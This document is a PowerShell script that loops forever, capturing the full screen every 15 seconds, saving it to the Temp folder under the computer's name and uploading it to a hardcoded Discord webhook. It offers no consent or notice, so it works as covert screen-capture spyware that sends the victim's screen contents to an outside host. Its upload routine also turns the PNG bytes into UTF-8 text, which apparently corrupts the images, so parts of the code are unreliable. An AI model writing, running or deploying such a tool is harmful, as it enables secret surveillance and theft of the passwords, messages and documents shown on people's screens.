function Discord-Upload {
    param (
        [Parameter(Mandatory = $True, ValueFromPipeline = $True)]
        [Alias("f")]
        [string]$SourceFilePath
    )

    # Replace with your Discord Webhook URL
    $WebhookUrl = "https://discord.com/api/webhooks/1581798072084734022/CC55GS_ymEiqPMrDrgEc_dizvbZAnMqLoQrzkKEd-x8rOSyOGcKZ13HC3b2GhcJOfbRT
"

    $fileName = Split-Path $SourceFilePath -leaf
    
    try {
        # Read the file content as bytes
        $fileBytes = [System.IO.File]::ReadAllBytes($SourceFilePath)
        
        # Create the multipart form data
        $boundary = [System.Guid]::NewGuid().ToString()
        $lf = "`r`n"
        
        # Build the body
        $bodyLines = @(
            "--$boundary"
            "Content-Disposition: form-data; name=""content""" # Optional message text
            ""
            "Screenshot captured" 
            "--$boundary"
            "Content-Disposition: form-data; name=""files[]""; filename=""$fileName"""
            "Content-Type: image/png"
            ""
        )
        
        $body = ($bodyLines | ForEach-Object { $_ + $lf }) + [System.Text.Encoding]::UTF8.GetString($fileBytes) + "$lf--$boundary--"
        
        # Convert body to bytes
        $bodyBytes = [System.Text.Encoding]::UTF8.GetBytes($body)

        # Send request to Discord
        Invoke-RestMethod -Uri $WebhookUrl -Method Post -Body $bodyBytes -ContentType "multipart/form-data; boundary=$boundary"
        
        Write-Host "[$(Get-Date)] Uploaded: $fileName" -ForegroundColor Green
    }
    catch {
        Write-Host "[$(Get-Date)] Upload failed for $fileName : $_" -ForegroundColor Red
    }
}

while($true) {
    Add-Type -AssemblyName System.Windows.Forms,System.Drawing

    $screens = [Windows.Forms.Screen]::AllScreens
    $top    = ($screens.Bounds.Top    | Measure-Object -Minimum).Minimum
    $left   = ($screens.Bounds.Left   | Measure-Object -Minimum).Minimum
    $width  = ($screens.Bounds.Right  | Measure-Object -Maximum).Maximum
    $height = ($screens.Bounds.Bottom | Measure-Object -Maximum).Maximum

    $bounds   = [Drawing.Rectangle]::FromLTRB($left, $top, $width, $height)
    $bmp      = New-Object -TypeName System.Drawing.Bitmap -ArgumentList ([int]$bounds.Width), ([int]$bounds.Height)
    $graphics = [Drawing.Graphics]::FromImage($bmp)

    $graphics.CopyFromScreen($bounds.Location, [Drawing.Point]::Empty, $bounds.Size)

    $tempPath = "$env:USERPROFILE\AppData\Local\Temp\$env:computername-Capture.png"
    $bmp.Save($tempPath)
    $graphics.Dispose()
    $bmp.Dispose()
    
    start-sleep -Seconds 15
    
    # Upload to Discord
    $tempPath | Discord-Upload
}
